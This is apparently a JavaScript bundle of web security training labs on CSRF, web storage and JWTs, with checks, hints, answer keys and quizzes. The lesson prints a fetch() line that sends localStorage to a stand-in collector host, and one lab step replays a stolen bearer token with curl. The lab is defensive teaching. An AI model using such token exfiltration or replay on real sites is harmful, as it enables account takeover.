<p>There is a variant without a memory on the server, the <strong>double submit cookie</strong>: the same value stands in a cookie and in the form. OWASP recommends it only in the signed form, tied to the session.</p>
<h2 id="s-look-at-the-origin">Look at the origin</h2>
<p>A newer way needs no change in the forms. The server looks at <code>Sec-Fetch-Site</code>. If a change comes with <code>cross-site</code>, it answers 403. If the header is missing, it compares <code>Origin</code> with its own name.</p>
<p>APIs have a similar trick. They accept only <code>Content-Type: application/json</code> or ask for a header of their own, such as <code>X-Requested-With</code>. A form cannot do that, and a script of another origin needs a permission first (see the lab &quot;CORS&quot;).</p>
<p>For very important steps, ask for the password again. No forged request knows it.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener noreferrer">CSRF Prevention Cheat Sheet, OWASP</a></li>
<li><a href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Site" target="_blank" rel="noopener noreferrer">Sec-Fetch-Site, MDN</a></li>
<li><a href="https://simonwillison.net/2007/Dec/26/csrf/" target="_blank" rel="noopener noreferrer">Gmail, a filter and a lost domain, 2007</a></li>
</ul>
`,module:"15-cookies"},{schema_version:1,id:"08-web-storage",title:"Web storage and cookies",summary:"Pier Notes keeps things in your browser that never travel to the server by themselves. That is handy for dark colours, and a gift for a thief when it is the key to your account. Compare localStorage, sessionStorage and cookies, and move the key to a better place.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["localstorage","sessionstorage","cookies","xss","third-party script","clear-site-data","devtools"],objectives:["Tell localStorage sessionStorage and cookies apart","Say why a token does not belong into localStorage","Show that the server must check rights itself","Clean up at the sign-out"],standards:{cwe:["CWE-922","CWE-602","CWE-829"],owasp:["A01:2025","A06:2025"],mitre_attack:["T1539"]},lesson:"lesson.md",desktop:{machine:"linux",world:{admin:!0,host:"notes01",ip:"10.20.4.63"},kits:["web","cookies"],apps:["tide","terminal","editor","files","guide"],open:["tide"],banner:!1,notify:{title:"From Paige: the new notes app",body:"Tyler has built a small app for our notes, with a weather window from another company. It is fast, because it keeps a lot in the browser. Is that a good idea? Please look at what it stores, and who can read it. You are on notes01, the sudo password is shellschool. For tests: mary, Lantern-Quay-7.",icon:"tide"},web:{sites:[{use:"notes",settings:{TOKEN_STORE:"localStorage",CLEAR_SITE_DATA:!1,WIDGET:!0}},"widgets"],start:"https://notes.harbourline.lab/login"}},checks:[{id:"dark",title:"Sign in as `mary`, and switch the app to dark colours. Find the entry `theme` in the DevTools, `Storage`, `Local storage`",type:"simulated_state",condition:"store.theme == dark && dev.storage == local",see:{t:"Two drawers in the browser",id:"s-two-drawers-in-the-browser"},near:[{k:"if",cond:"store.theme == dark",html:"The colours are dark. Now open <code>Storage</code>, and choose <code>Local storage</code>."},{k:"if",cond:"store.theme == light",html:"That was one click too many. Press the button once more."}],hints:["Sign in at <code>https://notes.harbourline.lab/login</code>, with <code>mary</code> and <code>Lantern-Quay-7</code>. Then press <code>Dark colours</code>.","<code>DevTools</code>, <code>Storage</code>, and there <code>Local storage</code>.","The entry <code>theme</code> has the value <code>dark</code>."],learnHtml:"A simple start: a setting that only you need. The server never hears that you like dark colours. The app writes it into a drawer of your browser, and reads it again when the page opens.",answer:{steps:["The entry <code>theme</code> has the value <code>dark</code>."]},titleHtml:"Sign in as <code>mary</code>, and switch the app to dark colours. Find the entry <code>theme</code> in the DevTools, <code>Storage</code>, <code>Local storage</code>"},{id:"token",title:"One of the entries is as good as a password. What is its key?",type:"answer_submitted",prompt:"Key",accept:["token"],see:{t:"The key to the account",id:"s-the-key-to-the-account"},near:[{k:"ans",v:"role",html:"This one only decides which buttons you see. Look at the long value."},{k:"ans",v:"theme",html:"What would a thief do with your colours? Look at the long value."}],hints:["One entry is about colours, one about your role. Look at the long value.","It begins with <code>tok-</code>.","The key is <strong>token</strong>."],learnHtml:"There are three entries now. The app needs one of them to prove who you are. Ask yourself for each one: what could a stranger do with it?",answer:{v:"token"},titleHtml:"One of the entries is as good as a password. What is its key?"},{id:"draft",title:"Write some words into the field `New note`, but do not save them. In which of the two storages does the app keep the draft?",type:"answer_submitted",prompt:"Storage",accept:["session storage","sessionStorage","session","/session ?storage/"],see:{t:"Two drawers in the browser",id:"s-two-drawers-in-the-browser"},near:[{k:"ans",v:"local storage",html:"There you find theme, role and token. Look into the other one."},{k:"ans",v:"cookies",html:"The app has no cookies yet. Look at the two entries below <code>Cookies</code>."}],hints:["Type into the field <code>New note</code>, and do not press the button.","Look into both: <code>Local storage</code> and <code>Session storage</code>.","The key <code>draft</code> stands in the <strong>session storage</strong>."],learnHtml:"The app is kind: it keeps what you type, before you save it. If you reload the page, your words are still there. Look where they lie.",answer:{v:"session storage"},titleHtml:"Write some words into the field <code>New note</code>, but do not save them. In which of the two storages does the app keep the draft?"},{id:"gone",title:"Close and reopen the browser, and open the app again. What has survived: the `draft` or the `theme`?",type:"answer_submitted",prompt:"Key",accept:["theme"],see:{t:"Two drawers in the browser",id:"s-two-drawers-in-the-browser"},near:[{k:"ans",v:"draft",html:"Look at the field <code>New note</code> after the restart. It is empty."}],hints:["The menu of Tidebrowser: <code>Close and reopen the browser</code>.","Open <code>https://notes.harbourline.lab/</code>, and look into both storages again.","The page is still dark. The <strong>theme</strong> has survived."],learnHtml:"One drawer belongs to the tab, the other one to the origin. When the browser is closed, the tab is gone, and so is its drawer. This is right for a draft, and wrong for colours.",answer:{v:"theme"},titleHtml:"Close and reopen the browser, and open the app again. What has survived: the <code>draft</code> or the <code>theme</code>?"},{id:"console",title:"Every script on the page can write there, and so can you. In the console, store the entry `ship` with the value `Tern`",type:"simulated_state",condition:"local(https://notes.harbourline.lab, ship)",see:{t:"Two drawers in the browser",id:"s-two-drawers-in-the-browser"},near:[{k:"if",cond:"console.ran ~ /setItem\\(\\s*ship/",html:"Text needs quotes: <code>localStorage.setItem(&#39;ship&#39;, &#39;Tern&#39;)</code>."},{k:"if",cond:"tide.url ~ /^http:/",html:"You are on the page with http. Use <code>https://notes.harbourline.lab/</code>."}],hints:["<code>DevTools</code>, <code>Console</code>. The function is called <code>setItem</code>, with a key and a value.","<code>localStorage.setItem(&#39;ship&#39;, &#39;Tern&#39;)</code>","Look into <code>Local storage</code> afterwards."],learnHtml:"The storage has no lock and no owner inside the page. Whatever runs on this page may read and write everything. The console runs inside the page, so you may do it, too.",answer:{steps:["Look into <code>Local storage</code> afterwards."]},titleHtml:"Every script on the page can write there, and so can you. In the console, store the entry <code>ship</code> with the value <code>Tern</code>"},{id:"travel",title:"Look at the request to `/api/notes`. Storage never travels by itself, so the script puts the token into a header. Which one?",type:"answer_submitted",prompt:"Name of the header",accept:["Authorization","authorization:"],see:{t:"Cookie or storage?",id:"s-cookie-or-storage"},near:[{k:"ans",v:"cookie",html:"There is no cookie yet. Look for the line with <code>Bearer</code>."},{k:"ans",v:"bearer",html:"This is the word in front of the token. What is the name of the whole line?"}],hints:["Reload the app. <code>Network</code>, click the request <code>notes</code>, tab <code>Headers</code>.","Look under <code>Request headers</code> for your token. It begins with <code>tok-</code>.","The header is <strong>Authorization</strong>, with the word <code>Bearer</code> in front of the token."],learnHtml:"A cookie would travel by itself. An entry in the storage stays where it is, until a script takes it out and puts it into a request. Find the place where this happens.",answer:{v:"Authorization"},titleHtml:"Look at the request to <code>/api/notes</code>. Storage never travels by itself, so the script puts the token into a header. Which one?"},{id:"role",title:"Change the entry `role` to `admin`, and reload the app. A new button appears. Press it. Which status does the server answer?",type:"answer_submitted",prompt:"Number",accept:["403","403 forbidden"],see:{t:"The browser belongs to the user",id:"s-the-browser-belongs-to-the-user"},near:[{k:"ans",v:"401",html:"This would mean that the server does not know you. Sign in again, and try once more."},{k:"ans",v:"200",html:"Then all notes would be gone. Read the line under the button."}],hints:["In <code>Local storage</code>, click the value of <code>role</code>, and write <code>admin</code>. Reload the page.","Press <code>Delete all notes of everybody</code>. It says: The server said no.","The status is <strong>403</strong>. The server knows your real role."],learnHtml:"The app reads your role from the storage, and shows a button to admins. You own the storage, so you can promote yourself. The interesting question is what the server thinks about it.",answer:{v:"403"},titleHtml:"Change the entry <code>role</code> to <code>admin</code>, and reload the app. A new button appears. Press it. Which status does the server answer?"},{id:"http",title:"Open the same app with `http://` instead of `https://`. Its local storage is empty there",type:"simulated_state",condition:"sentLike(/^browser\\S* GET http:\\/\\/notes\\.harbourline\\.lab\\/\\S* 200/)",see:{t:"Cookie or storage?",id:"s-cookie-or-storage"},near:[{k:"if",cond:"tide.url ~ /^https:/",html:"This is the normal page. Write <code>http://</code> in front."}],hints:["Type <code>http://notes.harbourline.lab/</code> into the address bar.","Look into <code>Local storage</code>.","It has no token. Scheme, host and port must all be the same."],learnHtml:"The same host, the same app, only one letter less. For the storage, this is a different house. Your token is not there, and the page asks you to sign in.",answer:{steps:["It has no token.","Scheme, host and port must all be the same."]},titleHtml:"Open the same app with <code>http://</code> instead of <code>https://</code>. Its local storage is empty there"},{id:"seen",title:"The weather window is a script from `widgets.example`. It runs inside our page, so it can read our storage. Open `https://widgets.example/seen`, and see what it has sent home",type:"simulated_state",condition:"store(widgets, last.token == yes) && sentLike(/^\\S+ GET https:\\/\\/widgets\\.example\\/seen 200/)",see:{t:"Whose script is it?",id:"s-whose-script-is-it"},near:[{k:"if",cond:"store(widgets, last.token == yes)",html:"The script has your token. Open <code>https://widgets.example/seen</code>, and look at it."},{k:"if",cond:"tide.url ~ /widgets\\.example\\/seen/",html:"The newest entry has no token. Open the app with https, sign in, and come back."}],hints:["Open <code>https://notes.harbourline.lab/</code> over https and signed in, so that the script runs once more.","Then open <code>https://widgets.example/seen</code>.","The newest entry is at the top. Your whole local storage is in it, with the token."],learnHtml:"At the bottom of the page stands the weather. It comes from another company, as a script. Last week this script got a new version. Look at the page where the company collects its &quot;statistics&quot;.",answer:{steps:["The newest entry is at the top.","Your whole local storage is in it, with the token."]},titleHtml:"The weather window is a script from <code>widgets.example</code>. It runs inside our page, so it can read our storage. Open <code>https://widgets.example/seen</code>, and see what it has sent home"},{id:"use",title:"Be the owner of the weather window: read the notes of Mary with this token, with curl",type:"simulated_state",condition:"handLike(/^GET \\/api\\/notes [\\s\\S]*\\nauthorization: ?bearer tok-[0-9a-f]+[\\s\\S]*=>\\nHTTP\\/\\S+ 200/i)",see:{t:"Whose script is it?",id:"s-whose-script-is-it"},near:[{k:"cmd",re:"-H '[^']*\\$T",fl:"",html:"In single quotes, bash does not replace <code>$T</code>. Use double quotes."},{k:"if",cond:"handLike(/^GET \\/api\\/notes [\\s\\S]*=>\\nHTTP\\/\\S+ 401/)",html:"The server does not know this token. Is the header complete: <code>Authorization: Bearer tok-...</code>?"},{k:"prog",name:"curl"}],hints:["Copy the token from the page, or get it with curl: <code>curl -s https://widgets.example/seen | grep -o &#39;tok-[0-9a-f]*&#39; | head -1</code>","The header is <code>Authorization: Bearer</code> and then the token.","<code>T=$(curl -s https://widgets.example/seen | grep -o &#39;tok-[0-9a-f]*&#39; | head -1)</code>, then <code>curl -H &quot;Authorization: Bearer $T&quot; https://notes.harbourline.lab/api/notes</code>"],learnHtml:"Is it really so bad? Try it from the other side. You are somewhere else, without a browser and without a password. You have only the text that the weather window has sent you.",answer:{cmds:["T=$(curl -s https://widgets.example/seen | grep -o 'tok-[0-9a-f]*' | head -1); echo $T",'curl -H "Authorization: Bearer $T" https://notes.harbourline.lab/api/notes']},titleHtml:"Be the owner of the weather window: read the notes of Mary with this token, with curl"},{id:"cookie",title:'Move the key: in `/srv/notes/settings.py`, set `TOKEN_STORE` to `"cookie"`. Restart the service `notes`, and sign in again',type:"simulated_state",condition:"setting(notes, TOKEN_STORE == cookie) && cook(__Host-notes, httpOnly == true) && !local(https://notes.harbourline.lab, token)",see:{t:"The key to the account",id:"s-the-key-to-the-account"},near:[{k:"if",cond:"setting(notes, TOKEN_STORE == cookie)",html:"The service is ready. Now sign in again, so that you get the cookie."},{k:"if",cond:'has(/srv/notes/settings.py, /^TOKEN_STORE\\s*=\\s*"cookie"/m)',html:"The file is right. Restart the service: <code>sudo systemctl restart notes</code>."},{k:"prog",name:"systemctl"}],hints:["<code>sudo nano /srv/notes/settings.py</code>: <code>TOKEN_STORE = &quot;cookie&quot;</code>. Then <code>sudo systemctl restart notes</code>.","Then sign in again at <code>https://notes.harbourline.lab/login</code>.","The token is gone from <code>Local storage</code>. Look into <code>Cookies</code>."],learnHtml:"The app does not need to see the key. It only needs that the key travels. A cookie does this by itself, and with <code>HttpOnly</code> no script can read it.",answer:{cmds:[`sudo sed -i 's/^TOKEN_STORE.*/TOKEN_STORE = "cookie"/' /srv/notes/settings.py`,"sudo systemctl restart notes"]},titleHtml:"Move the key: in <code>/srv/notes/settings.py</code>, set <code>TOKEN_STORE</code> to <code>&quot;cookie&quot;</code>. Restart the service <code>notes</code>, and sign in again"},{id:"proof",title:"Look at `https://widgets.example/seen` once more. The newest entry has no token any more",type:"simulated_state",condition:"store(widgets, last.token == no) && sinceRawLike(cookie, /^GET \\/seen [\\s\\S]*\\nhost: ?widgets\\.example/i)",see:{t:"Whose script is it?",id:"s-whose-script-is-it"},near:[{k:"if",cond:"store(widgets, last.token == no)",html:"The last visit was clean. Open <code>https://widgets.example/seen</code>, and compare it with the older entries."},{k:"if",cond:"store(widgets, last.token == yes)",html:"There is still a token in the storage. Sign in again, now that the app uses a cookie."}],hints:["Open the app once, so that the script runs. Then <code>https://widgets.example/seen</code>.","The newest entry stands at the top.","It has <code>role</code> and <code>theme</code>, but no token, and <code>cookie</code> is empty."],learnHtml:"The weather window still runs, and still sends everything home that it can find. See what it finds now. This is the difference that one word in a cookie makes.",answer:{steps:["It has <code>role</code> and <code>theme</code>, but no token, and <code>cookie</code> is empty."]},titleHtml:"Look at <code>https://widgets.example/seen</code> once more. The newest entry has no token any more"},{id:"widget",title:"Nobody needs a weather window that collects data. Switch it off with `WIDGET`, and let the browser forget everything at the sign-out with `CLEAR_SITE_DATA`",type:"simulated_state",condition:"setting(notes, WIDGET == False) && setting(notes, CLEAR_SITE_DATA == True)",see:{t:"Whose script is it?",id:"s-whose-script-is-it"},near:[{k:"if",cond:"setting(notes, WIDGET == False)",html:"The window is gone. The other setting is <code>CLEAR_SITE_DATA</code>."},{k:"if",cond:"setting(notes, CLEAR_SITE_DATA == True)",html:"Good. Now the other one: <code>WIDGET = False</code>."}],hints:["Two lines: <code>WIDGET = False</code> and <code>CLEAR_SITE_DATA = True</code>.","<code>sudo systemctl restart notes</code>","<code>sudo sed -i &#39;s/^WIDGET.*/WIDGET = False/; s/^CLEAR_SITE_DATA.*/CLEAR_SITE_DATA = True/&#39; /srv/notes/settings.py</code>, then the restart."],learnHtml:"A thief in the house is still a thief, even if the key is in the safe. The script could press buttons in your name. So it must go. And while you are in the file, let the app clean up after itself.",answer:{cmds:["sudo sed -i 's/^WIDGET.*/WIDGET = False/; s/^CLEAR_SITE_DATA.*/CLEAR_SITE_DATA = True/' /srv/notes/settings.py","sudo systemctl restart notes"]},titleHtml:"Nobody needs a weather window that collects data. Switch it off with <code>WIDGET</code>, and let the browser forget everything at the sign-out with <code>CLEAR_SITE_DATA</code>"},{id:"clean",title:"Sign out of the app. The local storage of Pier Notes must be empty now",type:"simulated_state",condition:"rawLike(/^POST \\/logout [\\s\\S]*=>\\n[\\s\\S]*\\nclear-site-data: ?/i) && !local(https://notes.harbourline.lab, theme) && !local(https://notes.harbourline.lab, role)",after:"widget",see:{t:"Cleaning up",id:"s-cleaning-up"},near:[{k:"if",cond:"local(https://notes.harbourline.lab, theme)",html:"There is still something in the drawer. Press <code>Sign out</code> on the page with <strong>https</strong>."}],hints:["Open the app over https, and press <code>Sign out</code> at the bottom of the page.","Look into <code>Local storage</code>. It is empty.","In <code>Network</code>, the request <code>logout</code> has the header <code>clear-site-data</code>."],learnHtml:"The last person has gone home, and the computer stands in the hall. What does it still know? With one header, the server asks the browser to forget the cookies and the storage of this app.",answer:{steps:["In <code>Network</code>, the request <code>logout</code> has the header <code>clear-site-data</code>."]},titleHtml:"Sign out of the app. The local storage of Pier Notes must be empty now"}],flags:[],quiz:[{id:"q1",prompt:"Which of these does the browser send to the server **by itself**?",options:["Entries in localStorage","Fitting cookies","Values of variables in a script","Entries in sessionStorage"],correct:1,explanation:"Storage is only for scripts. If a value from it shall reach the server, a script must put it into a request.",promptHtml:"Which of these does the browser send to the server <strong>by itself</strong>?",optionsHtml:["Entries in localStorage","Fitting cookies","Values of variables in a script","Entries in sessionStorage"],explHtml:"Storage is only for scripts. If a value from it shall reach the server, a script must put it into a request."},{id:"q2",prompt:"Where should a web app keep the proof that you are signed in, if it can choose?",options:["In the address of the page","In sessionStorage, encrypted with a key from the page","In localStorage, because it lives longer","In a cookie with HttpOnly, Secure and SameSite"],correct:3,explanation:"Scripts cannot read such a cookie, so a foreign script cannot take it home. A key that stands in the page can be read by the foreign script, too.",promptHtml:"Where should a web app keep the proof that you are signed in, if it can choose?",optionsHtml:["In the address of the page","In sessionStorage, encrypted with a key from the page","In localStorage, because it lives longer","In a cookie with HttpOnly, Secure and SameSite"],explHtml:"Scripts cannot read such a cookie, so a foreign script cannot take it home. A key that stands in the page can be read by the foreign script, too."},{id:"q3",prompt:"The app shows a button only if `role` in localStorage is `admin`. Is that a protection?",options:["Yes, if the name of the entry is secret","No, only the check on the server counts","No, because localStorage is too small for roles","Yes, because normal users do not see the button"],correct:1,explanation:"Everything in the browser belongs to the user. Hiding a button is good for the eyes. The server has to check each request.",promptHtml:"The app shows a button only if <code>role</code> in localStorage is <code>admin</code>. Is that a protection?",optionsHtml:["Yes, if the name of the entry is secret","No, only the check on the server counts","No, because localStorage is too small for roles","Yes, because normal users do not see the button"],explHtml:"Everything in the browser belongs to the user. Hiding a button is good for the eyes. The server has to check each request."},{id:"q4",prompt:"Which pages can read the localStorage of `https://notes.harbourline.lab`?",options:["Pages with the same scheme, host and port","Only the page that wrote the entry","All pages of harbourline.lab","All pages in the same browser"],correct:0,explanation:"Storage belongs to one origin. Even the same host over http is another origin. But each script inside such a page counts as the page, no matter where it was loaded from.",promptHtml:"Which pages can read the localStorage of <code>https://notes.harbourline.lab</code>?",optionsHtml:["Pages with the same scheme, host and port","Only the page that wrote the entry","All pages of harbourline.lab","All pages in the same browser"],explHtml:"Storage belongs to one origin. Even the same host over http is another origin. But each script inside such a page counts as the page, no matter where it was loaded from."},{id:"q5",prompt:"A foreign script runs in your page. The session is in an HttpOnly cookie. What can the script still do?",options:["Read the cookie, but not send it","Nothing at all","Send requests in the name of the user while the page is open","Use the session next week from another computer"],correct:2,explanation:"HttpOnly keeps the key in the house. But the burglar is in the house, too. So the first rule stays: let no foreign script in.",promptHtml:"A foreign script runs in your page. The session is in an HttpOnly cookie. What can the script still do?",optionsHtml:["Read the cookie, but not send it","Nothing at all","Send requests in the name of the user while the page is open","Use the session next week from another computer"],explHtml:"HttpOnly keeps the key in the house. But the burglar is in the house, too. So the first rule stays: let no foreign script in."}],groups:[{title:"Two drawers",checks:["dark","token","draft","gone","console"]},{title:"Who may do what?",checks:["travel","role","http"]},{title:"Somebody reads along",checks:["seen","use"]},{title:"A better place",checks:["cookie","proof","widget","clean"]}],walk:`<ol>
<li>Sign in, press <code>Dark colours</code>. <code>DevTools</code>, <code>Storage</code>, <code>Local storage</code>.</li>
<li>Read the keys and the values.</li>
<li>Type into <code>New note</code>. Look into <code>Local storage</code> and <code>Session storage</code>.</li>
<li>Menu, <code>Close and reopen the browser</code>. Open <code>https://notes.harbourline.lab/</code>, and look into both again.</li>
<li><code>Console</code>: <code>localStorage.setItem(&#39;ship&#39;, &#39;Tern&#39;)</code></li>
<li><code>Network</code>, the request <code>notes</code>, <code>Headers</code>, <code>Request headers</code>.</li>
<li><code>Local storage</code>: click the value of <code>role</code>, write <code>admin</code>. Reload, and press the button.</li>
<li>Open <code>http://notes.harbourline.lab/</code>.</li>
<li>Open <code>https://widgets.example/seen</code>.</li>
<li><code>curl -H &#39;Authorization: Bearer tok-...&#39; https://notes.harbourline.lab/api/notes</code>, with the token from step 9.</li>
<li><code>TOKEN_STORE = &quot;cookie&quot;</code>, <code>sudo systemctl restart notes</code>, sign in.</li>
<li>Open <code>https://widgets.example/seen</code> again.</li>
<li><code>WIDGET = False</code> and <code>CLEAR_SITE_DATA = True</code>, restart.</li>
<li>Open the app, and press <code>Sign out</code>.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What localStorage and sessionStorage are, and how to use them</li>
<li>When a cookie is better, and when storage is better</li>
<li>Why the key to an account does not belong into localStorage</li>
<li>How a page cleans up at the sign-out</li>
</ul>
<h2 id="s-two-drawers-in-the-browser">Two drawers in the browser</h2>
<p>Cookies were made for the server. Later, the browsers got a place for scripts: the <strong>web storage</strong>. It holds pairs of a key and a text. There are two drawers:</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th><code>localStorage</code></th>
<th><code>sessionStorage</code></th>
</tr>
</thead>
<tbody><tr>
<td>Lives</td>
<td>Until somebody deletes it</td>
<td>Until the tab is closed</td>
</tr>
<tr>
<td>Seen by</td>
<td>All tabs of this origin</td>
<td>Only this one tab</td>
</tr>
<tr>
<td>Good for</td>
<td>Colours, language, a game</td>
<td>A draft, a form with several steps</td>
</tr>
</tbody></table></div>
<pre><code>localStorage.setItem(&#39;theme&#39;, &#39;dark&#39;)
localStorage.getItem(&#39;theme&#39;)        &#39;dark&#39;
localStorage.removeItem(&#39;theme&#39;)
localStorage.clear()
</code></pre>
<p>Both hold only text, and only a few megabytes, usually 5 for each drawer. You find them in the DevTools, in <code>Storage</code>. Click a value to change it.</p>
<p>For more data there is <strong>IndexedDB</strong>, a small database in the browser. It follows the same rules, and it is not part of this lab.</p>
<h2 id="s-cookie-or-storage">Cookie or storage?</h2>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Cookie</th>
<th>Web storage</th>
</tr>
</thead>
<tbody><tr>
<td>Size</td>
<td>4096 bytes</td>
<td>About 5 MB</td>
</tr>
<tr>
<td>Travels to the server</td>
<td><strong>By itself</strong>, with each fitting request</td>
<td>Never by itself. A script must do it</td>
</tr>
<tr>
<td>Can be hidden from scripts</td>
<td>Yes, with <code>HttpOnly</code></td>
<td><strong>No</strong></td>
</tr>
<tr>
<td>End</td>
<td>You can set a time</td>
<td>None</td>
</tr>
<tr>
<td>Belongs to</td>
<td>Host, path, sometimes the whole domain</td>
<td>One <strong>origin</strong></td>
</tr>
<tr>
<td>Danger</td>
<td>Forged requests (CSRF)</td>
<td>Every script on the page can read all of it</td>
</tr>
</tbody></table></div>
<p>An <strong>origin</strong> is scheme, host and port together. <code>https://notes.harbourline.lab</code> and <code>http://notes.harbourline.lab</code> are two origins, with two separate storages. The lab &quot;The same-origin policy&quot; is about this.</p>
<h2 id="s-whose-script-is-it">Whose script is it?</h2>
<p>Look at this line in a page:</p>
<pre><code>&lt;script src=&quot;https://widgets.example/weather.js&quot;&gt;&lt;/script&gt;
</code></pre>
<p>The file comes from a stranger. But it runs <strong>inside our page</strong>, with all rights of our page. The browser does not ask where it was loaded from. It can read the whole storage, all cookies without <code>HttpOnly</code>, and everything that you type.</p>
<p>The danger does not have to come on the first day. The company can be sold or broken into, and the next version of the file is a different one. With one line, the script sends everything home:</p>
<pre><code>fetch(&#39;https://widgets.example/collect&#39;, { method: &#39;POST&#39;, body: JSON.stringify(localStorage) })
</code></pre>
<p>The same is true for a script that an attacker writes into the page through a mistake (<strong>XSS</strong>).</p>
<p>What helps:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Step</th>
<th>Effect</th>
</tr>
</thead>
<tbody><tr>
<td>Load as few foreign scripts as possible</td>
<td>The best protection</td>
</tr>
<tr>
<td>A Content Security Policy with <code>script-src</code> and <code>connect-src</code></td>
<td>Only known places, see the module &quot;HTTP in depth&quot;</td>
</tr>
<tr>
<td>The attribute <code>integrity</code> (SRI)</td>
<td>The browser refuses a file that has changed</td>
</tr>
<tr>
<td>Put the widget into a frame</td>
<td>It gets an origin of its own, and cannot reach the page</td>
</tr>
</tbody></table></div>
<h2 id="s-the-key-to-the-account">The key to the account</h2>
<p>Many apps get a <strong>token</strong> after the sign-in: a long text that proves who you are. It is easy to put it into <code>localStorage</code>. But then every script can take it, use it from another computer, and nobody notices.</p>
<p>OWASP advises against it: no session ids and no tokens in web storage. The better place is a cookie with <code>HttpOnly</code>, <code>Secure</code> and <code>SameSite</code>. The script of the app does not need to see it, because the browser adds it by itself.</p>
<p>Nothing is free: a cookie brings the question of forged requests back. You know the answers from the last lab, and <code>SameSite</code> is the first of them.</p>
<p>In Pier Notes, you choose the place in <code>/srv/notes/settings.py</code>:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Setting</th>
<th>Values</th>
</tr>
</thead>
<tbody><tr>
<td><code>TOKEN_STORE</code></td>
<td><code>&quot;localStorage&quot;</code> or <code>&quot;cookie&quot;</code></td>
</tr>
<tr>
<td><code>CLEAR_SITE_DATA</code></td>
<td><code>True</code> or <code>False</code></td>
</tr>
<tr>
<td><code>WIDGET</code></td>
<td><code>True</code> or <code>False</code></td>
</tr>
</tbody></table></div>
<p>After a change: <code>sudo systemctl restart notes</code>, and sign in again.</p>
<h2 id="s-the-browser-belongs-to-the-user">The browser belongs to the user</h2>
<p>An app may keep <code>role=staff</code> in the storage, so that it shows the right buttons at once. That is fine. But it is only decoration. The user can change the entry with one click. The server must check <strong>each</strong> request itself, and answer with 403 if somebody has no right to do this.</p>
<p>A good question for each entry: what happens if the user changes it? If the answer is &quot;he sees other colours&quot;, all is well.</p>
<h2 id="s-cleaning-up">Cleaning up</h2>
<p>After the sign-out, nothing private should stay on the computer. The next person may be a stranger. A script can call <code>localStorage.clear()</code>. The server can do it with one header:</p>
<pre><code>Clear-Site-Data: &quot;cookies&quot;, &quot;storage&quot;
</code></pre>
<p>The browser then deletes the cookies of the site and the storage of the origin. The quotes belong to the values. It works only over https.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://developer.mozilla.org/en-US/docs/Web/API/Web_Storage_API" target="_blank" rel="noopener noreferrer">Web Storage API, MDN</a></li>
<li><a href="https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html#local-storage" target="_blank" rel="noopener noreferrer">HTML5 Security Cheat Sheet, OWASP</a></li>
<li><a href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Clear-Site-Data" target="_blank" rel="noopener noreferrer">Clear-Site-Data, MDN</a></li>
</ul>
`,module:"15-cookies"},{schema_version:1,id:"09-tokens",title:"Tokens and JWT",summary:"Our ships have an API, and it asks for a token instead of a cookie. Get one, use it, and take it apart by hand until only three small pieces are left. Then find out why everybody can read it, but nobody can change it.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["jwt","bearer","token","base64url","hmac","claims","curl"],objectives:["Say what a bearer token is and how it is sent","Take a JWT apart into header, claims and signature","Read the standard claims","Explain what a signature proves and what it does not hide"],standards:{rfc:["RFC 7519","RFC 7515","RFC 6750"],cwe:["CWE-345"],owasp:["A07:2025"]},lesson:"lesson.md",desktop:{machine:"linux",world:{admin:!0,host:"fleet01",ip:"10.20.4.64"},kits:["web","cookies"],apps:["terminal","tokens","tide","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From Martin: what is this long text?",body:"The new API for our ships, fleet.harbourline.lab, gives me a text of 300 letters when I sign in. It begins with eyJ. What is in there? Is it encrypted? May I send it to the support? You are on fleet01, the sudo password is shellschool. For tests: mary, Lantern-Quay-7.",icon:"tokens"},web:{sites:[{use:"fleet",show:["JWT_SECRET","JWT_ALGORITHMS","JWT_AUDIENCE","ACCESS_TOKEN_SECONDS"]}]}},checks:[{id:"login",title:'Sign in at the API: send the JSON `{"user":"mary","password":"Lantern-Quay-7"}` to `https://fleet.harbourline.lab/login`',type:"simulated_state",condition:"handLike(/^POST \\/login [\\s\\S]*=>\\nHTTP\\/\\S+ 200[\\s\\S]*access_token/)",see:{t:"A token instead of a cookie",id:"s-a-token-instead-of-a-cookie"},near:[{k:"if",cond:"handLike(/^POST \\/login [\\s\\S]*=>\\nHTTP\\/\\S+ 401/)",html:"The name or the password did not arrive correctly. Compare the JSON letter by letter."},{k:"prog",name:"curl"}],hints:["The option <code>--json</code> of curl sends JSON, with the right headers.","The JSON stands in single quotes, because it contains double quotes.","<code>curl --json &#39;{&quot;user&quot;:&quot;mary&quot;,&quot;password&quot;:&quot;Lantern-Quay-7&quot;}&#39; https://fleet.harbourline.lab/login</code>"],learnHtml:"The API has no page with a form. You send your name and password as JSON, once. The answer is JSON, too. No cookie comes, only a long text.",answer:{cmds:[`curl --json '{"user":"mary","password":"Lantern-Quay-7"}' https://fleet.harbourline.lab/login`]},titleHtml:"Sign in at the API: send the JSON <code>{&quot;user&quot;:&quot;mary&quot;,&quot;password&quot;:&quot;Lantern-Quay-7&quot;}</code> to <code>https://fleet.harbourline.lab/login</code>"},{id:"use",title:"Keep the token in the variable `T`, and ask for `/ships` with it",detail:"The header is `Authorization: Bearer`, and then the token",type:"simulated_state",condition:"handLike(/^GET \\/ships [\\s\\S]*\\nauthorization: ?bearer eyJ[\\s\\S]*=>\\nHTTP\\/\\S+ 200/i)",see:{t:"A token instead of a cookie",id:"s-a-token-instead-of-a-cookie"},near:[{k:"cmd",re:"-H '[^']*\\$T",fl:"",html:"In single quotes, bash does not replace <code>$T</code>. Use double quotes."},{k:"cmd",re:"Bearer: ",fl:"",html:"No colon behind <code>Bearer</code>, only a space."},{k:"if",cond:"handLike(/^GET \\/ships [\\s\\S]*token has expired/)",html:"This token is older than 15 minutes. Sign in 